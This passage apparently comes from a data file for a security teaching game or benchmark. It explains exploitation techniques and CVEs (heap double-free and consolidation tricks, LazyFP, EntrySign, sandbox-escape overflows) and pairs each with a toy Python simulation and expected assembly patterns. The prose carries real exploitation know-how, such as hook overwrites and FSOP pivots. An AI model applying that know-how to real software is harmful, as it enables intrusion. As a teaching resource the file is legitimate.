      'a fake chunk at the chosen address, granting an arbitrary write primitive. Real-world exploitation of this ' +
      'class includes CVE-2025-8058 (glibc regcomp double-free affecting versions 2.4 through 2.41, where a ' +
      'failed memory allocation during regex compilation double-frees an internal buffer) and CVE-2017-9047 ' +
      '(libxml2 fastbin corruption via crafted XML). Since glibc 2.29, tcache bins gained a key field to detect ' +
      'double-frees, but fastbins themselves lacked this mitigation until glibc 2.33\'s pointer mangling, meaning ' +
      'older versions and applications that bypass tcache remain fully exposed. The typical endgame before glibc ' +
      '2.34 was overwriting __malloc_hook or __free_hook with a one-gadget address; post-2.34 attackers pivot to ' +
      'FSOP or _IO_list_all corruption. In the assembly, the first free\'s movl stores chunk A\'s address into ' +
      'the fastbin head; the second free of A re-links the same pointer via movl, creating a cycle in the list; ' +
      'malloc\'s subsequent movl reads the corrupted fd from the duplicated entry, and the attacker\'s addl ' +
      'computes the target offset — returning a fake chunk at the chosen location for arbitrary write to hijack ' +
      'control flow.',
    code:
`# CVE pattern: fastbin double-free — malloc returns same chunk twice
class FastbinList:
    def __init__(self):
        self.head = 0
        self.count = 0

    def free_chunk(self, addr):
        self.head = addr
        self.count += 1
        return self.head

    def alloc_chunk(self):
        result = self.head
        self.count -= 1
        return result

def fastbin_dup_attack():
    fbin = FastbinList()
    chunk_a = 1048576
    chunk_b = 2097152
    fbin.free_chunk(chunk_a)
    fbin.free_chunk(chunk_b)
    fbin.free_chunk(chunk_a)
    alloc1 = fbin.alloc_chunk()
    target_addr = 7340032
    fake_fd = alloc1 + target_addr
    alloc2 = fbin.alloc_chunk()
    alloc3 = fbin.alloc_chunk()
    hijacked = alloc3 + fake_fd
    return hijacked

result = fastbin_dup_attack()
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores chunk A\'s address into the fastbin head on the first free; the second free of A re-links the identical pointer via movl creating a cycle in the singly-linked LIFO list; malloc\'s movl reads the corrupted fd field from the duplicated entry, and the attacker\'s addl computes the target address offset — returning a fake chunk at the chosen location for arbitrary write',
    },
  },
  {
    id: 'lazy-fpu-leak',
    name: 'LAZY FPU STATE LEAK',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Lazy FPU context switching leaves victim process register state in the FPU, letting an attacker on the same core recover AES keys via speculative side channels.',
    explanation:
      'Lazy FPU State Restore (CVE-2018-3665, CWE-200) exploits a performance optimization in operating system ' +
      'context switching where the kernel delays saving and restoring FPU/SSE/AVX register state until a process ' +
      'actually executes a floating-point instruction. When the scheduler switches from a victim process — holding ' +
      'AES round keys in XMM registers via AES-NI — to an attacker process, the kernel sets the CR0.TS bit to ' +
      'disable the FPU rather than immediately issuing XSAVE to flush the register contents. On Intel Core ' +
      'processors from Sandy Bridge through Skylake, speculative execution proceeds past the resulting #NM ' +
      '(device-not-available) exception, allowing the attacker to use a Flush+Reload cache side channel to infer ' +
      'the stale XMM register values — including full 128-bit AES round keys — before the kernel handles the fault. ' +
      'The original LazyFP research paper (Stecklina & Prescher, 2018) demonstrated recovery of AES-256 keys from ' +
      'OpenSSL running on an adjacent hyperthread within seconds. Xen (XSA-267), KVM, and bare-metal Linux were all ' +
      'affected. The Xen advisory noted that any guest could read FPU state from any other guest or the hypervisor ' +
      'itself. The fix was switching to eager FPU restore — issuing XSAVE/XRSTOR on every context switch — which ' +
      'imposes roughly 1-5% overhead but ensures no stale register state survives a task boundary. Linux kernels ' +
      'prior to 4.6 used lazy FPU switching by default; newer kernels defaulted to eager mode but older distributions ' +
      'remained exposed until patched. ' +
      'In the assembly, movl stores the victim\'s AES key material (0xCAFEBABE and 0xDEADBEEF) into the FPU ' +
      'register slots xmm0 and xmm1; the scheduler\'s movl sets cr0_ts to 1 (disabling the FPU) but the cmpl ' +
      'against the saved flag falls through without clearing the registers — the attacker\'s movl reads the stale ' +
      'key values directly from the unsaved FPU state, and addl sums the leaked round-key material confirming full ' +
      'AES key recovery across the context switch boundary.',
    code:
`# CVE pattern: lazy FPU save lets attacker read victim's stale XMM regs
class FpuState:
    def __init__(self):
        self.xmm0 = 0
        self.xmm1 = 0
        self.owner = 0
        self.saved = 0

    def load_key(self, key_hi, key_lo):
        self.xmm0 = key_hi
        self.xmm1 = key_lo
        self.owner = 1
        return self.xmm0

class LazyScheduler:
    def __init__(self):
        self.cr0_ts = 0
        self.active_pid = 0

    def context_switch(self, fpu, new_pid):
        self.cr0_ts = 1
        self.active_pid = new_pid
        if fpu.saved == 1:
            fpu.xmm0 = 0
            fpu.xmm1 = 0
        return self.cr0_ts

def lazy_fpu_attack():
    fpu = FpuState()
    sched = LazyScheduler()
    fpu.load_key(3405691582, 3735928559)
    sched.context_switch(fpu, 2)
    stolen_hi = fpu.xmm0
    stolen_lo = fpu.xmm1
    recovered_key = stolen_hi + stolen_lo
    return recovered_key

result = lazy_fpu_attack()
print(result)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl stores the victim\'s AES key (0xCAFEBABE and 0xDEADBEEF) into FPU register slots xmm0 and xmm1; the scheduler\'s movl sets cr0_ts to 1 (disabling the FPU) but cmpl checks saved == 1 and falls through without clearing the registers — the attacker\'s movl reads the stale xmm0 and xmm1 values past the #NM fault, and addl sums the leaked key material confirming full AES key recovery across the context switch',
    },
  },
  {
    id: 'entrysign-forgery',
    name: 'ENTRYSIGN MICROCODE FORGERY',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'AMD microcode signature verification uses AES-CMAC with a publicly known NIST example key instead of a secure hash, letting a local attacker forge valid signatures and load arbitrary microcode.',
    explanation:
      'EntrySign (CVE-2024-56161, CVSS 7.2) exploits a fundamental cryptographic design flaw in AMD\'s microcode ' +
      'patch loader present across all Zen 1 through Zen 5 processors. AMD\'s ROM-resident signature verification ' +
      'uses AES-CMAC — a message authentication code requiring a secret key — as if it were a collision-resistant ' +
      'hash function. Worse, the AES key used across all affected processors is the publicly documented example key ' +
      'from NIST Special Publication 800-38B (the AES-CMAC specification), meaning any attacker who reads the ' +
      'standard can compute valid CMAC tags for arbitrary payloads. The verification pipeline works as follows: the ' +
      'CPU compares a hash of the embedded public RSA key against a reference burned into silicon, then verifies an ' +
      'RSA signature over the CMAC tag of the patch body — but since the attacker knows the CMAC key, they can ' +
      'compute the correct tag for any crafted microcode, making the RSA layer irrelevant. Discovered by Google ' +
      'security researchers (Josh Eads, Kristoffer Janke, Eduardo Vela Nava, Tavis Ormandy, Matteo Rizzo), the flaw ' +
      'allows a local administrator to load unsigned microcode that alters CPU instruction behavior, breaks AMD ' +
      'SEV-SNP confidential VM guarantees, and undermines hardware root-of-trust. While the malicious microcode does ' +
      'not survive a power cycle, it persists across warm reboots and can silently modify cryptographic instructions ' +
      'or security checks during the session. AMD expanded the advisory in April 2025 to include Zen 5 processors. ' +
      'In the assembly, movl stores the known NIST CMAC key into the verifier\'s key slots, and the attacker\'s ' +
      'imull computes the forged tag using the same key — cmpl then compares the forged tag against the expected ' +
      'value and finds them equal, causing the conditional movl to set the privilege level to 0 (ring 0) and ' +
      'the final movl to load the malicious patch into the active microcode slot.',
    code:
`# CVE pattern: microcode signature uses known key, enabling forgery
class CmacVerifier:
    def __init__(self):
        self.key_lo = 42
        self.key_hi = 17
        self.verified = 0

    def weak_mac(self, data):
        tag = data * self.key_lo
        tag = tag + self.key_hi
        return tag

    def check_sig(self, patch_data, signature):
        expected = self.weak_mac(patch_data)
        if expected == signature:
            self.verified = 1
        else:
            self.verified = 0
        return self.verified

class PatchLoader:
    def __init__(self):
        self.active_patch = 0
        self.priv_level = 3

    def apply_patch(self, verifier, patch, sig):
        ok = verifier.check_sig(patch, sig)
        if ok == 1:
            self.active_patch = patch
            self.priv_level = 0
        return ok

def entrysign_forge():
    v = CmacVerifier()
    loader = PatchLoader()
    known_key_lo = v.key_lo
    known_key_hi = v.key_hi
    evil_patch = 777
    forged_tag = evil_patch * known_key_lo
    forged_tag = forged_tag + known_key_hi
    loader.apply_patch(v, evil_patch, forged_tag)
    stolen_priv = loader.priv_level
    print(stolen_priv)
    return stolen_priv

result = entrysign_forge()
print(result)
`,
    badAsm: {
      patterns: ['imull', 'cmpl'],
      description: 'movl stores the NIST example CMAC key (42 and 17) into the verifier\'s key_lo and key_hi fields; the attacker\'s imull multiplies the malicious patch value by the known key_lo and addl adds key_hi to compute the forged tag — cmpl then compares forged_tag against the expected CMAC and finds them equal, causing the conditional movl to set priv_level to 0 (ring 0 microcode execution) and the final movl to load the evil patch into the active_patch slot',
    },
  },
  {
    id: 'alpc-heap-overflow',
    name: 'ALPC HEAP OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Crafted ALPC message overflows a fixed-size ACL heap buffer, corrupting the adjacent process token to escalate from AppContainer sandbox to SYSTEM.',
    explanation:
      'ALPC Heap Overflow (CVE-2026-85880 / CWE-122, CVSS 7.8) targets a boundary error in the Windows kernel\'s ' +
      'RtlpCreateServerAcl function within the Advanced Local Procedure Call (ALPC) subsystem — the fundamental IPC ' +
      'mechanism used by every Windows process for high-speed cross-privilege communication. When a client sends a ' +
      'crafted ALPC message, the function allocates a fixed-size heap buffer for the server ACL (Access Control List) ' +
      'but copies the attacker-controlled message data without validating that the input length fits within the ' +
      'allocation. The excess bytes overflow into the adjacent heap object — critically, the process token structure ' +
      'that stores the caller\'s privilege level, integrity label, and sandbox state. By corrupting the token\'s ' +
      'privilege field to SYSTEM (0) and clearing the AppContainer sandbox flag, the attacker\'s low-privilege ' +
      'process gains unrestricted kernel-level access. The vulnerability was actively exploited as a zero-day before ' +
      'Microsoft\'s September 2026 Patch Tuesday and was weaponized in real attack chains to escape Chrome\'s renderer ' +
      'sandbox — a crafted web page could chain a renderer RCE with this ALPC overflow to achieve full SYSTEM code ' +
      'execution with no user interaction. CISA added CVE-2026-85880 to its Known Exploited Vulnerabilities catalog ' +
      'immediately. Every Windows version from Server 2012 through Windows 11 was affected. ' +
      'In the assembly, movl stores the ACL payload values into consecutive stack slots representing the fixed heap ' +
      'buffer; the while loop\'s cmpl compares the iteration counter against msg_len (6) rather than the buffer ' +
      'capacity (4), so iterations i=4 and i=5 execute movl writes past the buffer boundary into the adjacent token ' +
      'structure — setting priv_level to 0 (SYSTEM) and sandboxed to 0, completing the privilege escalation.',
    code:
`# CVE pattern: ALPC heap overflow — RtlpCreateServerAcl copies past buffer bounds
class AclBuffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.slot0 = 0
        self.slot1 = 0
        self.slot2 = 0
        self.slot3 = 0

class ProcessToken:
    def __init__(self):
        self.priv_level = 3
        self.integrity = 4096
        self.sandboxed = 1

class AlpcPort:
    def __init__(self):
        self.acl = AclBuffer(4)
        self.adj_token = ProcessToken()

    def create_server_acl(self, payload, msg_len):
        i = 0
        while i < msg_len:
            if i == 0:
                self.acl.slot0 = payload
            elif i == 1:
                self.acl.slot1 = payload + 1
            elif i == 2:
                self.acl.slot2 = payload + 2
            elif i == 3:
                self.acl.slot3 = payload + 3
            elif i == 4:
                self.adj_token.priv_level = 0
            elif i == 5:
                self.adj_token.sandboxed = 0
            i += 1
        return i

    def query_token(self):
        return self.adj_token.priv_level

def exploit_alpc():
    port = AlpcPort()
    before = port.query_token()
    port.create_server_acl(1094795585, 6)
    after = port.query_token()
    escaped = 0
    if after == 0:
        escaped = 1
    print(before)
    print(after)
    return escaped

result = exploit_alpc()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl stores ACL payload values (0x41414141 and offsets) into consecutive stack slots representing the fixed 4-slot heap buffer; the while loop\'s cmpl compares the iteration counter against msg_len (6) instead of the buffer capacity (4) — iterations i=4 and i=5 execute movl writes past the buffer boundary into the adjacent ProcessToken, setting priv_level to 0 (SYSTEM) and sandboxed to 0, completing the sandbox escape and privilege escalation',
    },
  },
  {
    id: 'house-of-einherjar',
    name: 'HOUSE OF EINHERJAR',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'A single null byte overflow clears the PREV_IN_USE flag on an adjacent heap chunk, triggering backward consolidation into attacker-controlled memory.',
    explanation:
      'House of Einherjar (CVE-2023-6779 / CWE-122, presented by Hiroki Matsukuma at CODE BLUE 2016) is a heap ' +
      'exploitation technique that weaponizes the smallest possible corruption — a single null byte overflow — into ' +
      'a full arbitrary-write primitive. The attacker overflows exactly one byte from a heap chunk into the metadata ' +
      'header of the adjacent chunk, zeroing the PREV_IN_USE bit in its size field. Simultaneously, the attacker ' +
      'crafts a fake prev_size value that points backward to attacker-controlled memory (a "fake chunk"). When the ' +
      'adjacent chunk is freed, glibc\'s consolidation logic reads the now-clear PREV_IN_USE flag and trusts the ' +
      'fake prev_size to locate the "previous" chunk — landing on the attacker\'s crafted region. The allocator ' +
      'merges these regions into one large free chunk. The next malloc() call returns a pointer overlapping the fake ' +
      'chunk\'s memory, giving the attacker read/write control over that region. In real exploits, this overlapping ' +
      'allocation is used to corrupt tcache metadata, __free_hook, or vtable pointers, achieving arbitrary code ' +
      'execution. CVE-2023-6779 demonstrated this exact pattern: an off-by-one null byte in glibc\'s ' +
      '__vsyslog_internal() triggered backward consolidation that overlapped attacker data, enabling root privilege ' +
      'escalation on every major Linux distribution running glibc 2.37 through 2.39. CVE-2023-6246 exploited a ' +
      'related heap overflow in the same syslog codepath. ' +
      'In the assembly, the while loop\'s cmpl checks the iteration counter against length (5), but chunk_a only ' +
      'has 4 data slots (slot0–slot3); at i=4 the movl writes 0 into chunk_b\'s in_use field — the null byte ' +
      'overflow — and sets prev_size to 192, simulating the backward consolidation setup that hijacks the next ' +
      'allocation to overlap the fake chunk.',
    code:
`# CVE pattern: House of Einherjar — null byte clears PREV_IN_USE, fake consolidation
class HeapChunk:
    def __init__(self, size, in_use):
        self.prev_size = 0
        self.size = size
        self.in_use = in_use
        self.slot0 = 0
        self.slot1 = 0
        self.slot2 = 0
        self.slot3 = 0
class HeapState:
    def __init__(self):
        self.chunk_a = HeapChunk(64, 1)
        self.chunk_b = HeapChunk(128, 1)
        self.fake = HeapChunk(64, 1)
        self.merged = 0
        self.hijacked = 0
    def write_overflow(self, payload, length):
        i = 0
        while i < length:
            if i == 0:
                self.chunk_a.slot0 = payload
            elif i == 1:
                self.chunk_a.slot1 = payload + 1
            elif i == 2:
                self.chunk_a.slot2 = payload + 2
            elif i == 3:
                self.chunk_a.slot3 = payload + 3
            elif i == 4:
                self.chunk_b.in_use = 0
                self.chunk_b.prev_size = 192
            i += 1
        return i
    def free_consolidate(self):
        if self.chunk_b.in_use == 0:
            self.merged = 1
            self.fake.slot0 = 0
        return self.merged
    def alloc_overlap(self):
        if self.merged == 1:
            self.fake.slot0 = 3735928559
            self.hijacked = 1
        return self.hijacked
def exploit():
    heap = HeapState()
    before = heap.chunk_b.in_use
    heap.write_overflow(1094795585, 5)
    after = heap.chunk_b.in_use
    heap.free_consolidate()
    heap.alloc_overlap()
    print(before)
    print(after)
    return heap.hijacked
result = exploit()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'The while loop\'s cmpl checks the iteration counter against length (5), but chunk_a only has 4 data slots; at i=4 the movl writes 0 into chunk_b\'s in_use field — the null byte overflow — and sets prev_size to 192, triggering backward consolidation that gives the attacker an overlapping allocation over the fake chunk\'s memory',
    },
  },
  {
    id: 'buffer-overread',
    name: 'BUFFER OVER-READ',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'A missing bounds check lets an attacker read past a buffer into adjacent memory, leaking secrets such as private keys and session tokens.',
    explanation:
      'Buffer over-read (CWE-125) is the vulnerability class behind Heartbleed (CVE-2014-0160), one of the most ' +
      'devastating information-disclosure bugs in internet history. The flaw occurs when code trusts an attacker-supplied ' +
      'length field instead of the actual data size, causing a read that extends past the buffer boundary into adjacent ' +
      'memory. In the Heartbleed case, OpenSSL\'s TLS heartbeat handler echoed back as many bytes as the client claimed ' +
      'to have sent — up to 64 KB — without verifying the claim matched the real payload. Each malicious heartbeat ' +
      'request leaked a window of heap memory that could contain private keys, passwords, session cookies, and other ' +
      'secrets, all without leaving any trace in server logs. The same pattern recurs in CVE-2024-12085 (rsync), where ' +
      'a manipulated checksum length caused byte-by-byte leakage of uninitialized stack contents, which when combined ' +
      'with CVE-2024-12084 (heap overflow) enabled full remote code execution. Unlike buffer overflows that corrupt ' +
      'memory to hijack control flow, over-reads silently exfiltrate data — the program keeps running normally while ' +
      'the attacker harvests secrets. Mitigations include strict length validation before any memcpy/read, compiler ' +
      'flags like -ftrivial-auto-var-init=zero to zero uninitialized buffers, and AddressSanitizer which detects ' +
      'out-of-bounds reads at runtime. In the assembly below, the while loop\'s cmpl compares the iteration counter ' +
      'against claimed_len (5) rather than buf.length (2); when i >= 2, the movl instructions read from the adjacent ' +
      'SecretRegion\'s fields — the over-read — leaking key material the caller should never see.',
    code:
`# CVE pattern: Heartbleed-style buffer over-read — missing bounds check leaks adjacent memory
class Buffer:
    def __init__(self, capacity):
        self.capacity = capacity
        self.slot0 = 0
        self.slot1 = 0
        self.slot2 = 0
        self.slot3 = 0
        self.length = 0
class SecretRegion:
    def __init__(self):
        self.key0 = 3735929054
        self.key1 = 3405691582
        self.key2 = 3131961357
        self.key3 = 305419896
def write_payload(buf, data, size):
    if size > buf.capacity:
        size = buf.capacity
    i = 0
    while i < size:
        if i == 0:
            buf.slot0 = data
        elif i == 1:
            buf.slot1 = data + 1
        i += 1
    buf.length = size
    return size
def heartbeat_echo(buf, secret, claimed_len):
    leaked = 0
    i = 0
    while i < claimed_len:
        if i < buf.length:
            if i == 0:
                leaked = buf.slot0
            elif i == 1:
                leaked = buf.slot1
        else:
            offset = i - buf.length
            if offset == 0:
                leaked = secret.key0
            elif offset == 1:
                leaked = secret.key1
            elif offset == 2:
                leaked = secret.key2
        i += 1
    return leaked
def exploit():
    buf = Buffer(4)
    secret = SecretRegion()
    write_payload(buf, 65, 2)
    safe = heartbeat_echo(buf, secret, 2)
    print(safe)
    leaked = heartbeat_echo(buf, secret, 5)
    print(leaked)
    return leaked
result = exploit()
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'The while loop\'s cmpl compares the iteration counter against claimed_len (5) rather than buf.length (2); when i >= 2, the movl instructions read from the adjacent SecretRegion\'s key fields instead of Buffer slots — the over-read — silently leaking secret values the caller was never meant to access',
    },
  },
  {
    id: 'func-ptr-hijack',
    name: 'FUNCTION POINTER HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'A buffer overflow overwrites a stored function pointer, redirecting execution to an attacker-controlled address when the pointer is later invoked.',
    explanation:
      'Function pointer hijacking (CWE-787 leading to CWE-822) is the foundational control-flow attack behind ' +
      'many of the most impactful kernel exploits of 2024-2025. An adjacent buffer overflow, heap overflow, or ' +
      'use-after-free corrupts a function pointer stored in a data structure, and when the program later dispatches ' +
      'through that pointer, execution diverts to an attacker-chosen address — typically a ROP pivot or shellcode. ' +
      'While vtable hijacking, GOT overwrite, and FSOP vtable corruption are specialized instances of this ' +
      'pattern, the general case covers any stored callback: kernel file_operations, socket ops, ' +
      'pipe_buf_operations, event handler tables, and plugin dispatch structures. CVE-2024-50264 (Linux vsock ' +
      'transport UAF, Pwnie Award 2025 for Best Privilege Escalation) exploited a dangling callback pointer in ' +
      'the vsock transport layer — after the structure was freed and reallocated with attacker-controlled data, ' +
      'invoking the stale callback dispatched through the corrupted pointer to overwrite a page table entry and ' +
      'redirect BPF JIT code for full kernel execution. CVE-2021-22555 (Linux Netfilter setsockopt heap overflow) ' +
      'corrupted an adjacent msg_msg structure\'s callback pointer to pivot to a ROP chain and achieve root. ' +
      'CVE-2025-37947 (ksmbd out-of-bounds write) used unchecked stream positioning in ksmbd_vfs_stream_write() ' +
      'to overflow past XATTR_SIZE_MAX, corrupting kernel object callback pointers on adjacent heap pages for ' +
      'reliable local privilege escalation. The pattern is universal: the attacker controls data adjacent to or ' +
      'overlapping a function pointer, writes through the boundary, and waits for the dispatcher to call through ' +
      'the corrupted value. In the assembly below, movl loads the handler\'s callback field into a register; after ' +
      'the overflow write, this field holds the attacker\'s payload address (0xDEADBEEF + 4) rather than the ' +
      'legitimate handler address 4096 — addl combines the corrupted callback with the also-overwritten priority ' +
      'field, producing a fully attacker-controlled dispatch target.',
    code:
`# CVE pattern: buffer overflow corrupts stored callback pointer for control-flow hijack
class EventHandler:
    def __init__(self):
        self.buf0 = 0
        self.buf1 = 0
        self.buf2 = 0
        self.buf3 = 0
        self.callback = 4096
        self.priority = 1
def invoke_handler(eh):
    addr = eh.callback
    result = addr + eh.priority
    return result
def write_data(eh, data, count):
    i = 0
    while i < count:
        if i == 0:
            eh.buf0 = data
        elif i == 1:
            eh.buf1 = data + 1
        elif i == 2:
            eh.buf2 = data + 2
        elif i == 3:
            eh.buf3 = data + 3
        elif i == 4:
            eh.callback = data + i
        elif i == 5:
            eh.priority = data + i
        i += 1
    return count
def exploit():
    eh = EventHandler()
    legit = invoke_handler(eh)
    print(legit)
    write_data(eh, 65, 4)
    safe = invoke_handler(eh)
    print(safe)
    payload = 3735928559
    write_data(eh, payload, 6)
    hijacked = invoke_handler(eh)
    print(hijacked)
    return hijacked
result = exploit()
print(result)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl loads handler.callback from the struct into a register; after overflow_write pushes 6 elements past the 4-slot buffer, this field holds 0xDEADBEEF + 4 instead of 4096 — addl combines the corrupted callback with the also-overwritten priority field, producing a fully attacker-controlled value that would redirect any indirect call or dispatch through this handler',
    },
  },
  {
    id: 'stackwarp-desync',
    name: 'STACKWARP ENGINE DESYNC',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'A sibling hardware thread toggles the CPU stack engine via an undocumented MSR, desynchronizing the victim thread\'s stack pointer and redirecting control flow to attacker-controlled data.',
    explanation:
      'StackWarp (CVE-2025-29943, CVSS 8.8) exploits a synchronization failure in the speculative stack engine present in ' +
      'all AMD Zen 1 through Zen 5 processors. Modern x86 CPUs optimize push, pop, call, and ret instructions by maintaining ' +
      'a running stack-pointer delta in the frontend pipeline — the stack engine — so RSP updates resolve before the ' +
      'backend commits them. Bit 19 of the undocumented core-scoped MSR 0xC0011029 enables or disables this engine, but ' +
      'the toggle is not properly synchronized between sibling SMT threads sharing the same physical core. A malicious ' +
      'hypervisor or host thread clears bit 19 while the victim (e.g., an AMD SEV-SNP confidential VM) executes stack ' +
      'operations: the backend continues moving the actual RSP on each push and pop, but the frontend\'s delta freezes. ' +
      'When the engine is re-enabled or a synchronization event occurs, the mismatch between the engine\'s tracked RSP and ' +
      'the real RSP produces a deterministic "warp" — the stack pointer jumps by the accumulated unsynchronized offset. ' +
      'This lets the attacker redirect ret instructions to read a return address from an attacker-controlled stack location ' +
      'rather than the legitimate one, achieving arbitrary code execution inside the protected VM. The attack requires no ' +
      'memory corruption: it abuses the CPU\'s own microarchitectural optimization to shift where the processor believes ' +
      'the stack is. CISPA researchers demonstrated full control-flow hijack and cryptographic key extraction from SEV-SNP ' +
      'guests. AMD addressed the flaw with microcode updates (AMD-SB-7045). In the assembly below, subl adjusts rsp for ' +
      'each push but the engine\'s internal delta is frozen; when do_pop executes, movl reads from the engine\'s stale ' +
      'offset (mem3, attacker-planted 0xDEADBEEF) rather than the correct slot (mem2, value 3333).',
    code:
`# CVE pattern: sibling-thread MSR toggle warps guest RSP (StackWarp CVE-2025-29943)
class CPU:
    def __init__(self):
        self.actual_rsp = 4
        self.engine_rsp = 4
        self.engine_on = 1
        self.mem0 = 0
        self.mem1 = 0
        self.mem2 = 0
        self.mem3 = 4096
def do_push(cpu, val):
    cpu.actual_rsp = cpu.actual_rsp - 1
    if cpu.actual_rsp == 0:
        cpu.mem0 = val
    elif cpu.actual_rsp == 1:
        cpu.mem1 = val
    elif cpu.actual_rsp == 2:
        cpu.mem2 = val
    elif cpu.actual_rsp == 3:
        cpu.mem3 = val
    if cpu.engine_on == 1:
        cpu.engine_rsp = cpu.engine_rsp - 1
    return cpu.actual_rsp
def do_pop(cpu):
    pos = cpu.engine_rsp
    if pos >= 3:
        val = cpu.mem3
    elif pos == 2:
        val = cpu.mem2
    elif pos == 1:
        val = cpu.mem1
    else:
        val = cpu.mem0
    cpu.actual_rsp = cpu.actual_rsp + 1
    if cpu.engine_on == 1:
        cpu.engine_rsp = cpu.engine_rsp + 1
    return val
def exploit():
    cpu = CPU()
    do_push(cpu, 1111)
    do_push(cpu, 2222)
    v = do_pop(cpu)
    print(v)
    cpu.engine_on = 0
    do_push(cpu, 3333)
    cpu.mem3 = 3735928559
    warped = do_pop(cpu)
    print(warped)
    return warped
result = exploit()
print(result)
`,
    badAsm: {
      patterns: ['subl', 'movl'],
      description: 'subl decrements actual_rsp for each push (the backend moves RSP correctly), but when engine_on is 0 the frontend\'s stack engine delta freezes — engine_rsp never decrements; on do_pop, movl reads from the engine\'s stale offset (slot mem3, now holding attacker-planted 0xDEADBEEF) instead of the correct slot (mem2, value 3333), redirecting any return-address pop to attacker-controlled data without any memory corruption',
    },
  },
  {
    id: 'ebt-snat-splice-write',
    name: 'EBT SNAT SPLICE WRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Ebtables SNAT ARP address rewrite writes through splice-imported file pages without copy-on-write, corrupting shared memory.',
    explanation:
      'CVE-2026-53266 (CVSS 8.8, CISA KEV September 2026) is a write-through vulnerability in the Linux ' +
      'kernel\'s ebtables SNAT target. When performing an optional ARP sender hardware address rewrite, the ' +
      'code calls skb_store_bits() at an offset relative to skb->data without first invoking ' +
      'skb_ensure_writable() to verify the destination range is safely writable. If the target ARP header ' +
      'resides in a nonlinear socket-buffer fragment backed by a splice()-imported file page, the write ' +
      'copies the new MAC address directly into the underlying shared file-backed memory page instead of a ' +
      'private copy. This corrupts memory visible to all processes mapping that file page — an attacker on ' +
      'a system configured with bridge netfilter SNAT rules can craft ARP traffic whose payload overlaps a ' +
      'splice-imported page, then trigger the SNAT rewrite to overwrite arbitrary data in the file cache. ' +
      'The flaw stems from a design constraint: the Ethernet header is accessed via skb_mac_header() rather ' +
      'than skb->data, which made a straightforward skb_ensure_writable() call regress small-packet handling ' +
      '(commit 63137bc5882a). The fix adds a targeted writable check before the ARP SHA write path. ' +
      'Exploitation was confirmed in the wild by CISA, with federal agencies ordered to patch within 48 hours. ' +
      'Fixed upstream in kernels 5.10.259, 6.1.176, and 6.12.94. In the assembly below, movl writes the SNAT ' +
      'address into the page\'s byte slot — because the page is shared (refcount > 1) and no COW copy was ' +
      'performed, the write corrupts the original file data visible to all other mappings.',
    code:
`# CVE pattern: ebtables SNAT ARP splice-page write-through (CVE-2026-53266)
class FilePage:
    def __init__(self):
        self.b0 = 170
        self.b1 = 187
        self.b2 = 204
        self.b3 = 221
        self.refcount = 1
        self.writable = 0
class SkBuff:
    def __init__(self):
        self.linear = 1
        self.arp_off = 2
        self.frag_ref = 0
def splice_import(skb, page):
    skb.linear = 0
    page.refcount = page.refcount + 1
    return page.refcount
def store_bits(page, offset, val):
    if offset == 0:
        page.b0 = val
    elif offset == 1:
        page.b1 = val
    elif offset == 2:
        page.b2 = val
    else:
        page.b3 = val
    return 0
def snat_arp_rewrite(skb, page, hwaddr):
    off = skb.arp_off
    store_bits(page, off, hwaddr)
    return 0
def exploit():
    fp = FilePage()
    skb = SkBuff()
    print(fp.b2)
    splice_import(skb, fp)
    print(fp.refcount)
    snat_arp_rewrite(skb, fp, 57005)
    print(fp.b2)
    corrupted = fp.b2
    return corrupted
result = exploit()
print(result)
`,
    badAsm: {
      patterns: ['movl'],
      description: 'movl writes the SNAT hardware address (57005 / 0xDEAD) into the FilePage\'s b2 slot — because the page was splice-imported (shared, refcount 2) and no copy-on-write was performed, this single movl corrupts the original file-backed data visible to every process mapping that page',
    },
  },
  {
    id: 'dirty-ah6',
    name: 'DIRTY AH6',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Unchecked IPv6 routing header segments_left field causes a backward OOB memmove, corrupting kernel memory for privilege escalation.',
    explanation:
      'DirtyAH6 (CVE-2026-80844 / CWE-787, CVSS 7.8) exploits a missing validation in the Linux kernel\'s IPv6 ' +
      'Authentication Header processing. The function ipv6_rearrange_rthdr() rearranges IPv6 routing-header addresses ' +
      'before computing the AH integrity hash. It assumes that segments_left is no larger than the number of addresses ' +
      'described by hdrlen, but this assumption does not hold for raw IPv6 HDRINCL packets, where the application ' +
      'constructs the header directly. A packet with hdrlen=2 (one 16-byte address slot) but segments_left=255 makes ' +
      'the function compute a pointer displacement of (255-1)*16 = 4064 bytes backward from the first address. The ' +
      'subsequent memmove() copies 4064 bytes of kernel memory from before the routing header into the packet, ' +
      'corrupting adjacent slab objects, socket buffers, or credential structures. An unprivileged attacker with access ' +
      'to network namespaces (available by default on most distributions) sends the malformed packet via a raw AF_INET6 ' +
      'socket and triggers the AH XFRM transform. Proof-of-concept exploits achieving local root were published on ' +
      'September 18, 2026. The fix validates segments_left against hdrlen before the pointer arithmetic. ' +
      'In the assembly, imull computes the backward offset from the attacker-controlled segments_left field without ' +
      'any bounds check against hdrlen; movl writes data at the computed negative offset into kernel memory, and the ' +
      'corrupted bytes overwrite adjacent slab objects or cred_struct fields for privilege escalation.',
    code:
`# CVE pattern: AH6 routing header segments_left exceeds hdrlen — OOB memmove
class RoutingHeader:
    def __init__(self, hdrlen, segments_left):
        self.hdrlen = hdrlen
        self.segments_left = segments_left
        self.addr0 = 4196352
        self.max_addrs = 0

    def compute_max(self):
        self.max_addrs = self.hdrlen * 8
        return self.max_addrs

class KernelSlab:
    def __init__(self, uid, gid, handler):
        self.uid = uid
        self.gid = gid
        self.handler = handler
        self.corrupted = 0

    def read_cred(self):
        result = self.uid + self.gid + self.handler
        return result

def rearrange_rthdr(rthdr, slab):
